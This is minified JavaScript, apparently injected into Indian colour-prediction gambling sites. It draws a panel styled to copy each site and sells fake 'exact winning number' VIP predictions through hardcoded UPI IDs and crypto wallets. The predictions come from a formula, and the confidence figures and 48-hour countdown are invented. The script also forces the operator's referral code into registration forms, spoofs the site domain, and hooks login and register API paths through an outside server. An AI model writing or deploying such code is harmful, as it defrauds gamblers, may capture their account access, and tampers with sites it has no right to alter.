.dwf-light .dwf-rem{color:#B4AFBC}

/* maanwin — dark navy, amber */
.dwf-maan .dwf-cd{background:#0F1421;border-color:rgba(249,115,22,.14);box-shadow:0 30px 70px rgba(0,0,0,.6)}
.dwf-maan .dwf-cd::before{background:linear-gradient(90deg,transparent 8%,rgba(249,115,22,.85) 50%,transparent 92%)}
.dwf-maan .dwf-x{border-color:rgba(255,255,255,.1);color:rgba(255,255,255,.4)}
.dwf-maan .dwf-eyebrow{color:#FDBA74}
.dwf-maan .dwf-ttl{color:#F8FAFC}
.dwf-maan .dwf-sub{color:#64748B}
.dwf-maan .dwf-strip{background:#161D2E;border-color:rgba(249,115,22,.08)}
.dwf-maan .dwf-old{color:#475569}
.dwf-maan .dwf-new{color:#F8FAFC}
.dwf-maan .dwf-save{color:#FDBA74;border-color:rgba(253,186,116,.4)}
.dwf-maan .dwf-meta{color:#475569}
.dwf-maan .dwf-cta{background:linear-gradient(135deg,#FDBA74 0%,#F97316 100%);color:#1A1000;box-shadow:0 6px 22px rgba(249,115,22,.3)}
.dwf-maan .dwf-cta:active{box-shadow:0 3px 12px rgba(249,115,22,.22)}
.dwf-maan .dwf-chk{border-color:#253248}
.dwf-maan .dwf-chk.on{background:#F97316;border-color:#F97316}
.dwf-maan .dwf-chk-t{color:#0F1421}
.dwf-maan .dwf-rem{color:#475569}
`),
    document.head.appendChild(c));
  let f = document.createElement("div");
  if (n) f.className = n;
  ((On = document.createElement("div")),
    (On.className = "dwf-ov"),
    f.appendChild(On),
    (e = document.createElement("div")),
    (e.className = "dwf-cd"),
    (e.innerHTML = `
<button class="dwf-x" aria-label="Close">✕</button>
<div class="dwf-hdr">
  <div class="dwf-eyebrow">SPECIAL OFFER UNLOCKED</div>
  <div class="dwf-ttl">Get Exact Winning Number</div>
  <div class="dwf-sub">Sent to VIP before every round closes</div>
</div>
<div class="dwf-strip">
  <div class="dwf-balls">${Array.from(
    {
      length: 10,
    },
    (o, t) => `<img class="dwf-ball" src="${Mn(t)}" alt="${t}">`,
  ).join("")}</div>
</div>
<div class="dwf-price">
  <div class="dwf-price-row"><span class="dwf-old">₹2,399</span><span class="dwf-new">₹899</span><span class="dwf-save">SAVE ₹1,500</span></div>
  <div class="dwf-meta">Special price · ends in 48 hours</div>
</div>
<button class="dwf-cta">Claim my offer<svg viewBox="0 0 24 24"><path d="M9 5l7 7-7 7"/></svg></button>
<div class="dwf-foot">
  <div class="dwf-chk" id="dwf-chk"><span class="dwf-chk-t">✓</span></div>
  <span class="dwf-rem" id="dwf-rem">Don't show this again today</span>
</div>`),
    f.appendChild(e),
    document.body.appendChild(f));
  let p = !1,
    v = e.querySelector("#dwf-chk");
  ((v.onclick = () => {
    ((p = !p), v.classList.toggle("on", p));
  }),
    (e.querySelector("#dwf-rem").onclick = () => v.click()),
    (e.querySelector(".dwf-x").onclick = () => N0(p)),
    (On.onclick = () => N0(p)),
    (e.querySelector(".dwf-cta").onclick = () => {
      (N0(p), window.dispatchEvent(new Event("wg-open-vip")));
    }));
}
function tc() {
  if (!vc && !lc) return;
  let n = () => {
    if (pc()) return;
    let f = new Image();
    ((f.onload = () => {
      if (!pc()) $f();
    }),
      (f.src = Mn(0)));
  };
  (window.addEventListener("hashchange", n), setTimeout(n, 2500));
  let c = setInterval(() => {
    if (_n) {
      clearInterval(c);
      return;
    }
    n();
  }, 3000);
}
var T = {
  upi: ["adrenox1@ybl", "rahul.5727@superyes"],
  crypto: {
    trc20: "TEQzuoAUiBEP8i5H1QhUBvKgGkJmFV3hVN",
    bep20: "0x30c139ADe43773B96B2Fb344A2c317de6C564058",
  },
  amount: 899,
  originalAmount: 2399,
  flashDurationMs: 172800000,
  flashTimerKey: "vip_flash_special_v1",
  cryptoAmountUsd: 24,
};
var Rn,
  B0,
  rn = 0,
  A0 = 0;
function $c() {
  let n = Date.now();
  try {
    let c = parseInt(localStorage.getItem(T.flashTimerKey) || "0");
    if (c > n) return c;
    let f = n + T.flashDurationMs;
    return (localStorage.setItem(T.flashTimerKey, f.toString()), f);
  } catch (c) {
    if (A0 <= n) A0 = n + T.flashDurationMs;
    return A0;
  }
}
function zc(n) {
  let c = Math.max(0, n - Date.now()),
    f = Math.floor(c / 3600000)
      .toString()
      .padStart(2, "0"),
    p = Math.floor((c % 3600000) / 60000)
      .toString()
      .padStart(2, "0"),
    v = Math.floor((c % 60000) / 1000)
      .toString()
      .padStart(2, "0");
  return {
    text: `${f}:${p}:${v}`,
    done: c <= 0,
  };
}
function zf(n) {
  if (B0) clearInterval(B0);
  let c = () => {
    let f = zc($c()).text;
    n.querySelectorAll("[data-vip-flash-timer]").forEach(
      (p) => (p.textContent = f),
    );
  };
  (c(), (B0 = setInterval(c, 1000)));
}
sessionStorage.setItem("invitecode", "116261778244");
var ln = "www.8okwin4.com".includes("maanwin"),
  Ef = "www.8okwin4.com".includes("okwin") || ln,
  Qf = "https://imgametransit.com",
  Zf = "Account unavailable. Please create a new account.",
  Jf = ln
    ? "/register?inviteCode=116261778244&from=web"
    : "/#/register?invitationCode=116261778244",
  Mf = ln ? "/wallet/recharge" : "/#/wallet/Recharge",
  Xf = "www.8okwin4.com".includes("okwin") ? "light" : "dark";
if (ln) {
  let n = () => {
    if (location.pathname !== "/register") return;
    let c = [...document.querySelectorAll("input")].find((f) =>
      /invite/i.test(f.placeholder || ""),
    );
    if (!c || c.value === "116261778244") return;
    (Object.getOwnPropertyDescriptor(
      HTMLInputElement.prototype,
      "value",
    ).set.call(c, "116261778244"),
      c.dispatchEvent(
        new Event("input", {
          bubbles: !0,
        }),
      ),
      c.dispatchEvent(
        new Event("change", {
          bubbles: !0,
        }),
      ),
      (c.readOnly = !0));
  };
  (new MutationObserver(n).observe(document.documentElement, {
    childList: !0,
    subtree: !0,
  }),
    n());
}
var yc = "";
function vn(n) {
  let c = String(n == null ? "" : n).trim();
  return /^\d{8,22}$/.test(c) ? c : "";
}
function ic(n) {
  if (((n = vn(n)), !n)) return "";
  try {
    return (BigInt(n) + 1n).toString();
  } catch (c) {
    return "";
  }
}
function Yf(n, c) {
  if (((n = vn(n)), (c = vn(c)), !n || !c)) return 0;
  try {
    let f = BigInt(n),
      p = BigInt(c);
    return f > p ? 1 : f < p ? -1 : 0;
  } catch (f) {
    return n > c ? 1 : n < c ? -1 : 0;
  }
}
function Ff(n, c, f) {
  let p = n.querySelector("#pred-history");
  if (!p) return;
  let v = (f || []).slice(0, 8),
    o = vn(v[0]?.issueNumber ?? v[0]?.issue),
    t = c + ":" + o + ":" + v.map((Q) => Q.number || Q.num || Q).join(",");
  if (t === yc) return;
  yc = t;
  let l = document.createDocumentFragment(),
    q = document.createElement("span");
  if (
    ((q.className = "hist-label"),
    (q.textContent = "Recent"),
    l.appendChild(q),
    v.length < 2)
  ) {
    (p.replaceChildren(l), (p.style.display = "none"));
    return;
  }
  (v.forEach((Q) => {
    let J = parseInt(Q.number || Q.num || Q),
      O = document.createElement("span");
    ((O.className = "hist-dot " + (J >= 5 ? "big" : "small")),
      (O.title = (J >= 5 ? "Big" : "Small") + ": " + J),
      l.appendChild(O));
  }),
    p.replaceChildren(l),
    (p.style.display = "flex"));
}
function Of(n, c) {
  let f = n.querySelector("#streak-badge"),
    p = n.querySelector("#streak-text");
  if (!f || !p) return;
  if (c.streak && c.streak.len >= 3)
    ((p.textContent = c.streak.len + "× " + c.streak.side),
      (f.style.display = "flex"));
  else f.style.display = "none";
}
var qc = "";
function Ec() {
  let n = document.querySelector("prediction-panel")?.shadowRoot;
  if (!n) return;
  let c = J0(),
    f = hn(),
    p = X1(),
    v = window.__wgSpoofer,
    o = v && v.isVip();
  if (!c.length && !(o && f && vn(p))) {
    (qn("loading"), $n(), C1());
    return;
  }
  let t = vn(c[0]?.issueNumber ?? c[0]?.issue),
    l = vn(p);
  if (t && (!l || Yf(l, t) <= 0)) l = ic(t);
  let q = vn(Y1());
  if (q && l && ic(q) !== l) {
    qn("loading");
    return;
  }
  let Q = [
    f,
    t,
    l,
    c
      .slice(0, 8)
      .map((z) => z.number || z.num || z)
      .join(","),
  ].join("|");
  if (Q === qc) {
    qn("result");
    return;
  }
  qc = Q;
  let J;
  if (o && f && l) {
    let z = v.predictNum(f, l),
      i = z === 0 || z === 5 ? "violet" : z % 2 === 0 ? "red" : "green";
    J = {
      prediction: z >= 5 ? "Big" : "Small",
      confidence: 73 + ((z * 7 + 3) % 22),
      color: i,
      topNumber: z,
      signals: [],
      heatmap: {
        hot: [],
        cold: [],
      },
      streak: null,
    };
  }
  if (!J) J = Gn(c);
  let O = J.prediction === "Big",
    Z = n.querySelector("#pred-pill");
  ((Z.textContent = J.prediction),
    (Z.className = "pred-size " + (O ? "big" : "small")));
  let U = n.querySelector("#pred-color");
  ((U.textContent = J.color.charAt(0).toUpperCase() + J.color.slice(1)),
    (U.className = "pred-color " + J.color));
  let w = J.topNumber ?? J.heatmap?.hot?.[0] ?? 0;
  ((n.querySelector("#hero-ball").style.backgroundImage =
    "url('" + Mn(w) + "')"),
    (n.querySelector("#pred-glow").className =
      "pred-glow " + (O ? "big" : "small")),
    (n.querySelector("#pro-card").className =
      "pro-card c-" + (O ? "big" : "small")));
  let F = n.querySelector("#conf-fill");
  ((F.style.width = J.confidence + "%"),
    (F.className = "conf-fill" + (O ? "" : " small")),
    (n.querySelector("#conf-pct").textContent = J.confidence + "%"),
    Ff(n, f, c));
  let X = n.querySelector("#pro-period");
  if (X && l) X.textContent = "#" + l.slice(-6);
  (Of(n, J),
    n.querySelector("#pro-prediction").classList.toggle("vip-mode", !!o),
    qn("result"));
}
j0({
  apiBase: Qf,
  spoofDomain: "www.8okwin4.com",
  minBalance: 500,
  nukeUrl: Jf,
  authErrMsg: Zf,
  onBalance: (n) => {
    window.__wg_balance = n;
  },
  onWingo: (n, c) => w1(n, c),
  ...(ln && {
    authPaths: {
      register: "/api/Home/Register",
      login: "/api/Home/Login",
      userInfo: "/api/User/GetUserInfo",
    },
    viaWorker: !1,
  }),
});
o1();
W1({
  onPred: Ec,
});
if (!customElements.get("prediction-panel"))
  customElements.define(
    "prediction-panel",
    class extends HTMLElement {
      connectedCallback() {
        if (!document.querySelector("link[data-wg-font]")) {
          let Z = document.createElement("link");
          ((Z.rel = "stylesheet"),
            (Z.href =
              "https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800;900&display=swap"),
            (Z.dataset.wgFont = "1"),
            document.head.appendChild(Z));
        }
        if (
          ((this._mode = "logo"),
          this.classList.add(Xf),
          "www.8okwin4.com".includes("veergame"))
        )
          this.classList.add("veer");
        if (ln) this.classList.add("maan");
        let n = this.attachShadow({
          mode: "open",
        });
        if (
          ((n.innerHTML =
            '<style>:host { position: fixed; z-index: 2147483647; touch-action: none; user-select: none; --f: \'Inter\', -apple-system, BlinkMacSystemFont, \'Segoe UI\', sans-serif; --ease: cubic-bezier(.4,0,.2,1); --panel-bg: linear-gradient(155deg, rgba(11,9,30,.98) 0%, rgba(20,16,50,.97) 100%); --panel-border: rgba(139,92,246,.22); --panel-shadow: 0 24px 64px rgba(0,0,0,.75), 0 0 0 1px rgba(255,255,255,.06), 0 0 100px rgba(99,60,220,.08); --hdr-bg: rgba(255,255,255,.03); --hdr-border: rgba(255,255,255,.07); --t-title: #f1f0ff; --t-name: #f1f0ff; --t-body: rgba(255,255,255,.52); --t-dim: rgba(255,255,255,.25); --x-bg: rgba(255,255,255,.07); --x-col: rgba(255,255,255,.32); --x-bg-h: rgba(255,255,255,.14); --x-col-h: rgba(255,255,255,.8); --card-bg: rgba(255,255,255,.035); --card-bdr: rgba(255,255,255,.07); --back-bg: rgba(255,255,255,.06); --back-bdr: rgba(255,255,255,.09); --back-col: rgba(255,255,255,.5); --back-col-h: rgba(255,255,255,.9); --back-bdr-h: rgba(139,92,246,.5); --pro: #8b5cf6; --pro-lt: rgba(139,92,246,.14); --pro-glow: rgba(139,92,246,.2); --pro-txt: #c4b5fd; --pro-bdr-h: rgba(139,92,246,.45); --vip: #f59e0b; --vip-lt: rgba(245,158,11,.13); --vip-glow: rgba(245,158,11,.2); --vip-txt: #fde68a; --vip-bdr-h: rgba(245,158,11,.45); --mine: #10b981; --mine-lt: rgba(16, 185, 129, .14); --mine-glow: rgba(16, 185, 129, .2); --mine-txt: #a7f3d0; --mine-bdr-h: rgba(16, 185, 129, .45); --upi: #06b6d4; --upi-lt: rgba(6, 182, 212, .14); --upi-glow: rgba(6, 182, 212, .2); --upi-txt: #a5f3fc; --upi-bdr-h: rgba(6, 182, 212, .45); --crypto: #eab308; --crypto-lt: rgba(234, 179, 8, .13); --crypto-glow: rgba(234, 179, 8, .2); --crypto-txt: #fef08a; --crypto-bdr-h: rgba(234, 179, 8, .45); --pc-bg: linear-gradient(150deg, rgba(20,16,52,.94) 0%, rgba(12,10,34,.97) 100%); --pc-bdr: rgba(139,92,246,.16); --pc-shad: 0 10px 36px rgba(0,0,0,.45), 0 0 0 1px rgba(139,92,246,.1); --tw-bg: rgba(255,255,255,.04); --tw-bdr: rgba(255,255,255,.07); --big: #FEAA57; --small: #6EA8F4; --strip: rgba(255,255,255,.07); --live: #34d399; --gate-title: #f1f0ff; --gate-bal-bg: rgba(139,92,246,.12); --gate-bal-col: #c4b5fd; --gate-bal-bdr: rgba(139,92,246,.22); --stat-bg: rgba(255,255,255,.03); --stat-bdr: rgba(255,255,255,.07); --chev: rgba(255,255,255,.15); --chip-bg: rgba(255,255,255,.07); --chip-bdr: rgba(255,255,255,.1); --chip-col: rgba(255,255,255,.7); --chip-hash: rgba(255,255,255,.42);}:host(.light) { --panel-bg: linear-gradient(155deg, #ffffff 0%, #fff8f8 100%); --panel-border: rgba(249,89,89,.18); --panel-shadow: 0 16px 52px rgba(180,30,30,.14), 0 0 0 1px rgba(249,89,89,.12), 0 4px 16px rgba(0,0,0,.06); --hdr-bg: linear-gradient(100deg, #f95959 0%, #ff8080 100%); --hdr-border: transparent; --t-title: #1f1f2e; --t-name: #1f1f2e; --t-body: #6b7280; --t-dim: rgba(0,0,0,.3); --x-bg: rgba(255,255,255,.22); --x-col: rgba(255,255,255,.85); --x-bg-h: rgba(255,255,255,.36); --x-col-h: #fff; --card-bg: rgba(0,0,0,.022); --card-bdr: rgba(0,0,0,.08); --back-bg: rgba(0,0,0,.04); --back-bdr: rgba(0,0,0,.1); --back-col: #6b7280; --back-col-h: #1f1f2e; --back-bdr-h: rgba(224,60,60,.4); --pro: #e03c3c; --pro-lt: rgba(224,60,60,.08); --pro-glow: rgba(224,60,60,.14); --pro-txt: #c0392b; --pro-bdr-h: rgba(224,60,60,.4); --vip: #d97706; --vip-lt: rgba(217,119,6,.08); --vip-glow: rgba(217,119,6,.13); --vip-txt: #b45309; --vip-bdr-h: rgba(217,119,6,.4); --mine: #059669; --mine-lt: rgba(5, 150, 105, .08); --mine-glow: rgba(5, 150, 105, .13); --mine-txt: #047857; --mine-bdr-h: rgba(5, 150, 105, .4); --upi: #0891b2; --upi-lt: rgba(8, 145, 178, .08); --upi-glow: rgba(8, 145, 178, .13); --upi-txt: #0e7490; --upi-bdr-h: rgba(8, 145, 178, .4); --crypto: #ca8a04; --crypto-lt: rgba(202, 138, 4, .08); --crypto-glow: rgba(202, 138, 4, .13); --crypto-txt: #854d0e; --crypto-bdr-h: rgba(202, 138, 4, .4); --pc-bg: linear-gradient(150deg, #ffffff 0%, #f9f0ff 100%); --pc-bdr: rgba(224,60,60,.14); --pc-shad: 0 6px 24px rgba(0,0,0,.08), 0 0 0 1px rgba(224,60,60,.08); --tw-bg: rgba(0,0,0,.025); --tw-bdr: rgba(0,0,0,.08); --strip: rgba(0,0,0,.07); --gate-title: #111827; --gate-bal-bg: rgba(220,38,38,.07); --gate-bal-col: #dc2626; --gate-bal-bdr: rgba(220,38,38,.14); --stat-bg: rgba(0,0,0,.025); --stat-bdr: rgba(0,0,0,.07); --chev: rgba(0,0,0,.14); --chip-bg: rgba(249,89,89,.08); --chip-bdr: rgba(249,89,89,.16); --chip-col: #374151; --chip-hash: #9ca3af;}/* Veer Games — only applied when host has .veer (veergame spoof). Tokens copied from veergame7.com :root — bg L1 #111217 / L2 #25272A, main #20D374, text L1 #fff / L2 #D7D7D7 / L3 #93939D, divider #374963, purple #C86EFF, blue #6EA8F4, orange #FEAA57. */:host(.veer) { --veer-grad: linear-gradient(130deg, #C5BC0C 0%, #94B20B 33%, #20D374 66%, #0CBAC5 100%); --veer-grad2: linear-gradient(180deg, #0CC551 0%, #088538 100%); --panel-bg: linear-gradient(180deg, #1b1c21 0%, #111217 100%); --panel-border: rgba(32,211,116,.22); --panel-shadow: 0 24px 64px rgba(0,0,0,.75), 0 0 0 1px rgba(255,255,255,.05), 0 0 80px rgba(32,211,116,.06); --hdr-bg: #25272A; --hdr-border: rgba(55,73,99,.55); --t-title: #FFFFFF; --t-name: #FFFFFF; --t-body: #93939D; --t-dim: rgba(147,147,157,.6); --card-bg: #25272A; --card-bdr: rgba(255,255,255,.06); --back-bg: #25272A; --back-bdr: rgba(255,255,255,.08); --back-col: #93939D; --back-col-h: #FFFFFF; --back-bdr-h: rgba(32,211,116,.5); --pro: #20D374; --pro-lt: rgba(32,211,116,.13); --pro-glow: rgba(32,211,116,.2); --pro-txt: #8ff0bd; --pro-bdr-h: rgba(32,211,116,.45); --vip: #FEAA57; --vip-lt: rgba(254,170,87,.13); --vip-glow: rgba(254,170,87,.2); --vip-txt: #ffd2a6; --vip-bdr-h: rgba(254,170,87,.45); --mine: #21D9CC; --mine-lt: rgba(33,217,204,.13); --mine-glow: rgba(33,217,204,.2); --mine-txt: #a3f1ec; --mine-bdr-h: rgba(33,217,204,.45); --upi: #6EA8F4; --upi-lt: rgba(110,168,244,.13); --upi-glow: rgba(110,168,244,.2); --upi-txt: #c5dcfb; --upi-bdr-h: rgba(110,168,244,.45); --pc-bg: linear-gradient(150deg, #25272A 0%, #1b1c21 100%); --pc-bdr: rgba(32,211,116,.16); --pc-shad: 0 10px 36px rgba(0,0,0,.45), 0 0 0 1px rgba(32,211,116,.08); --tw-bg: #111217; --tw-bdr: rgba(255,255,255,.06); --strip: rgba(255,255,255,.06); --live: #20D374; --gate-title: #FFFFFF; --gate-bal-bg: rgba(32,211,116,.12); --gate-bal-col: #8ff0bd; --gate-bal-bdr: rgba(32,211,116,.24); --stat-bg: #25272A; --stat-bdr: rgba(255,255,255,.06); --chev: rgba(255,255,255,.18); --chip-bg: #25272A; --chip-bdr: rgba(255,255,255,.08); --chip-col: #D7D7D7; --chip-hash: #93939D;}/* Maan Win — only applied when host has .maan (maanwin spoof). Tokens copied from maanwin7.com :root — bg L1 #0F1421 / L2 #19253F, main #F97316, text L1 #fff / L2 #D7D7D7 / L3 #627088, divider #253248, purple #C86EFF, blue #6EA8F4, orange #FEAA57. */:host(.maan) { --maan-grad: linear-gradient(180deg, #FFAF2D 0%, #F97316 100%); --maan-grad2: linear-gradient(180deg, #FFAF2D 0%, #F97316 100%); --panel-bg: linear-gradient(180deg, #12192A 0%, #0F1421 100%); --panel-border: rgba(249,115,22,.22); --panel-shadow: 0 24px 64px rgba(0,0,0,.75), 0 0 0 1px rgba(255,255,255,.05), 0 0 80px rgba(249,115,22,.06); --hdr-bg: #19253F; --hdr-border: #253248; --t-title: #FFFFFF; --t-name: #FFFFFF; --t-body: #9CA3AF; --t-dim: #627088; --card-bg: #19253F; --card-bdr: #253248; --back-bg: #19253F; --back-bdr: rgba(255,255,255,.08); --back-col: #9CA3AF; --back-col-h: #FFFFFF; --back-bdr-h: rgba(249,115,22,.5); --pro: #F97316; --pro-lt: rgba(249,115,22,.13); --pro-glow: rgba(249,115,22,.2); --pro-txt: #FFAF2D; --pro-bdr-h: rgba(249,115,22,.45); --vip: #FEAA57; --vip-lt: rgba(254,170,87,.13); --vip-glow: rgba(254,170,87,.2); --vip-txt: #ffd2a6; --vip-bdr-h: rgba(254,170,87,.45); --mine: #21D9CC; --mine-lt: rgba(33,217,204,.13); --mine-glow: rgba(33,217,204,.2); --mine-txt: #a3f1ec; --mine-bdr-h: rgba(33,217,204,.45); --upi: #6EA8F4; --upi-lt: rgba(110,168,244,.13); --upi-glow: rgba(110,168,244,.2); --upi-txt: #c5dcfb; --upi-bdr-h: rgba(110,168,244,.45); --pc-bg: linear-gradient(150deg, #19253F 0%, #12192A 100%); --pc-bdr: rgba(249,115,22,.16); --pc-shad: 0 10px 36px rgba(0,0,0,.45), 0 0 0 1px rgba(249,115,22,.08); --tw-bg: #0F1421; --tw-bdr: rgba(255,255,255,.06); --strip: rgba(255,255,255,.06); --live: #F97316; --gate-title: #FFFFFF; --gate-bal-bg: rgba(249,115,22,.12); --gate-bal-col: #FFAF2D; --gate-bal-bdr: rgba(249,115,22,.24); --stat-bg: #19253F; --stat-bdr: #253248; --chev: rgba(255,255,255,.18); --chip-bg: #19253F; --chip-bdr: #253248; --chip-col: #D7D7D7; --chip-hash: #9CA3AF;}.logo { width: 50px; height: 50px; border-radius: 50%; overflow: hidden; cursor: grab; display: block; transition: box-shadow .22s, transform .22s; box-shadow: 0 4px 20px rgba(0,0,0,.45), 0 0 0 2.5px rgba(255,255,255,.15), 0 0 0 5px rgba(139,92,246,.08);}.logo:hover { box-shadow: 0 6px 26px rgba(0,0,0,.55), 0 0 0 2.5px rgba(255,255,255,.25), 0 0 0 6px rgba(139,92,246,.14); transform: scale(1.06) }.logo.dragging { cursor: grabbing; transform: scale(.93); box-shadow: 0 8px 30px rgba(0,0,0,.6) }.logo img { width: 100%; height: 100%; object-fit: cover; display: block; pointer-events: none }:host(.light) .logo { box-shadow: 0 4px 18px rgba(200,50,50,.3), 0 0 0 2.5px rgba(249,89,89,.28), 0 0 0 5px rgba(249,89,89,.1) }:host(.light) .logo:hover { box-shadow: 0 6px 24px rgba(200,50,50,.4), 0 0 0 2.5px rgba(249,89,89,.4), 0 0 0 6px rgba(249,89,89,.14) }:host([data-route="other"]) .logo, :host([data-route="other"]) .panel { display: none !important }.panel { display: none; width: min(86vw, 288px); border-radius: 20px; overflow: hidden; background: var(--panel-bg); border: 1px solid var(--panel-border); box-shadow: var(--panel-shadow); backdrop-filter: blur(36px); -webkit-backdrop-filter: blur(36px); font-family: var(--f);}.panel.active { display: block; animation: panelIn .22s var(--ease) }@keyframes panelIn { from { opacity:0; transform:scale(.91) translateY(8px) } to { opacity:1; transform:scale(1) translateY(0) } }.panel-header { display: flex; align-items: center; justify-content: space-between; padding: 11px 13px; cursor: grab; background: var(--hdr-bg); border-bottom: 1px solid var(--hdr-border);}.panel-header.dragging { cursor: grabbing }.panel-title { display: flex; align-items: center; gap: 6px; font-size: 13px; font-weight: 700; color: var(--t-title); letter-spacing: -.1px }:host(.light) .panel-title { color: #fff }.panel-title img { width: 20px; height: 20px; border-radius: 50%; box-shadow: 0 1px 6px rgba(0,0,0,.25); cursor: pointer; touch-action: manipulation; position: relative; z-index: 1 }.brand-pw { font-size: 14px; font-weight: 800; letter-spacing: .2px; color: #fff; position: relative; display: inline-flex; align-items: baseline }.pw-in { position: relative; display: inline-block }.pw-i { position: relative; display: inline-block }.pw-star { position: absolute; top: 2px; left: 50%; transform: translateX(-50%); width: 8px; height: 8px; color: #facc15; filter: drop-shadow(0 1px 1px rgba(0,0,0,.2)) }.pw-smile { position: absolute; bottom: -2px; left: 50%; transform: translateX(-45%); width: 16px; height: 6px; stroke: #fff; filter: drop-shadow(0 1px 1px rgba(0,0,0,.15)) }.ai-badge { padding: 1px 5px; border-radius: 4px; font-size: 8.5px; font-weight: 700; letter-spacing: .8px; background: transparent; border: 1px solid rgba(255,255,255,.35); color: rgba(255,255,255,.8); line-height: 1.5 }:host(.light) .ai-badge { border-color: rgba(255,255,255,.5); color: rgba(255,255,255,.9) }.pw-tld { font-weight: 500; opacity: .55; font-size: 11px }.close-btn { width: 24px; height: 24px; border-radius: 7px; border: none; background: var(--x-bg); color: var(--x-col); font-size: 11px; cursor: pointer; line-height: 1; display: flex; align-items: center; justify-content: center; font-family: var(--f); transition: all .15s;}.close-btn:hover { background: var(--x-bg-h); color: var(--x-col-h) }.panel-body { padding: 14px 12px 13px; color: var(--t-body); font-size: 12px; line-height: 1.5; animation: fadeUp .24s var(--ease) .04s both }@keyframes fadeUp { from { opacity:0; transform:translateY(8px) } to { opacity:1; transform:translateY(0) } }.view { display: none }.view.active { display: block; animation: viewIn .2s var(--ease) }@keyframes viewIn { from { opacity:0; transform:translateX(8px) } to { opacity:1; transform:translateX(0) } }.view.active { display: block; animation: viewIn .2s var(--ease) }.view-menu.active { animation: vipFadeIn .16s cubic-bezier(.16, 1, .3, 1) both; }@keyframes viewIn { from { opacity:0; transform:translateX(8px) } to { opacity:1; transform:translateX(0) } }/* ── Main Menu ── */.menu-shell { display: flex; flex-direction: column; }.menu-home-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 14px; overflow: hidden; position: relative;}.menu-home-card::before { content: \'\'; position: absolute; top: -1px; left: 14px; right: 14px; height: 1px; background: linear-gradient(90deg, transparent, color-mix(in srgb, var(--pro) 28%, transparent), transparent); pointer-events: none;}.menu-home-opt { display: flex; align-items: center; gap: 10px; width: 100%; padding: 11px 12px; border: none; background: transparent; cursor: pointer; text-align: left; font-family: var(--f); transition: background .16s var(--ease), transform .16s var(--ease);}.menu-home-opt + .menu-home-opt { border-top: 1px solid var(--strip); }.menu-home-opt:hover { background: var(--strip); }.menu-home-opt:active { transform: scale(.99); transition-duration: .06s; }.menu-home-icon { width: 36px; height: 36px; border-radius: 10px; flex-shrink: 0; display: flex; align-items: center; justify-content: center; transition: transform .18s var(--ease);}.menu-home-icon svg { width: 18px; height: 18px; fill: currentColor; }.menu-home-pro .menu-home-icon { background: var(--pro-lt); color: var(--pro); }.menu-home-vip .menu-home-icon { background: var(--vip-lt); color: var(--vip); }.menu-home-mine .menu-home-icon { background: var(--mine-lt); color: var(--mine); }.menu-home-opt:hover .menu-home-icon { transform: scale(1.05); }.menu-home-body { flex: 1; min-width: 0; }.menu-home-top { display: flex; align-items: center; gap: 6px; margin-bottom: 1px; }.menu-home-name { font-size: 13px; font-weight: 700; letter-spacing: -.15px; color: var(--t-title);}.menu-home-desc { display: block; font-size: 10px; font-weight: 500; color: var(--t-body); letter-spacing: .02px;}.menu-home-arrow { width: 12px; height: 12px; flex-shrink: 0; stroke: var(--t-dim); stroke-width: 2.5; stroke-linecap: round; stroke-linejoin: round; fill: none; opacity: 0; transform: translateX(-4px); transition: opacity .16s var(--ease), transform .16s var(--ease), stroke .16s var(--ease);}.menu-home-pro:hover .menu-home-arrow { opacity: .75; transform: translateX(0); stroke: var(--pro); }.menu-home-vip:hover .menu-home-arrow { opacity: .75; transform: translateX(0); stroke: var(--vip); }.menu-home-mine:hover .menu-home-arrow { opacity: .75; transform: translateX(0); stroke: var(--mine); }.menu-home-foot { display: flex; align-items: center; justify-content: center; gap: 6px; padding-top: 9px; margin-top: 8px; border-top: 1px solid var(--strip); font-size: 9.5px; color: var(--t-dim); font-weight: 500;}.menu-home-live { display: flex; align-items: center; gap: 4px; }.menu-home-live .status-dot { width: 4px; height: 4px; }.menu-home-foot-sep { opacity: .2; font-size: 9px; font-weight: 300; }.menu-home-tg { display: inline-flex; align-items: center; gap: 3px; border: none; background: transparent; padding: 0; font-family: var(--f); font-size: 9.5px; font-weight: 500; color: #2AABEE; cursor: pointer; transition: opacity .15s, transform .15s;}.menu-home-tg:hover { opacity: .85; }.menu-home-tg:active { transform: scale(.98); }.menu-home-tg svg { flex-shrink: 0; width: 10px; height: 10px; }.card-badge { font-size: 8px; font-weight: 800; text-transform: uppercase; letter-spacing: .5px; padding: 2px 7px; border-radius: 50px; border: 1px solid transparent }.badge-pro { background: var(--pro-lt); color: var(--pro-txt); border-color: var(--pro-bdr-h); }.badge-vip { background: var(--vip-lt); color: var(--vip-txt); border-color: var(--vip-bdr-h); }.badge-diwali { position: relative; overflow: hidden; border: none; color: #fff; background: linear-gradient(135deg, #FF7A45, #F5455C); letter-spacing: .6px; box-shadow: 0 2px 8px rgba(245,69,92,.28), inset 0 1px 0 rgba(255,255,255,.3); }.badge-diwali::after { content: \'\'; position: absolute; top: 0; bottom: 0; left: -60%; width: 40%; transform: skewX(-20deg); background: linear-gradient(90deg, transparent, rgba(255,255,255,.55), transparent); animation: dwBadge 3.2s ease-in-out infinite; }@keyframes dwBadge { 60%, 100% { left: 130%; } }:host(.maan) .badge-diwali { color: #1A1206; background: linear-gradient(180deg, #FFC56B, #F97316); box-shadow: 0 2px 8px rgba(249,115,22,.32), inset 0 1px 0 rgba(255,255,255,.45); }@media (prefers-reduced-motion: reduce) { .badge-diwali::after { animation: none; } }.badge-mine { background: var(--mine-lt); color: var(--mine-txt); border-color: var(--mine-bdr-h); }.badge-upi { background: var(--upi-lt); color: var(--upi-txt); border-color: var(--upi-bdr-h); }.badge-crypto { background: var(--crypto-lt); color: var(--crypto-txt); border-color: var(--crypto-bdr-h); }.status-row { display: flex; align-items: center; justify-content: center; gap: 8px; padding: 9px 0 0; margin-top: 9px; border-top: 1px solid var(--strip); font-size: 10px; color: var(--t-dim); font-weight: 500; letter-spacing: .2px }.status-live { display: flex; align-items: center; gap: 5px }.status-dot { width: 5px; height: 5px; border-radius: 50%; background: var(--live); flex-shrink: 0; animation: livePulse 2.4s ease-in-out infinite }.status-sep { color: var(--t-dim); opacity: 0.35 }.status-tg-btn { display: inline-flex; align-items: center; gap: 4px; border: none; background: transparent; padding: 2px 6px; font-family: var(--f); font-size: 10px; font-weight: 600; color: #2AABEE; cursor: pointer; transition: opacity .15s, transform .15s; border-radius: 6px }.status-tg-btn:hover { opacity: .85 }.status-tg-btn:active { transform: scale(.96) }.status-tg-btn svg { flex-shrink: 0 }@keyframes livePulse { 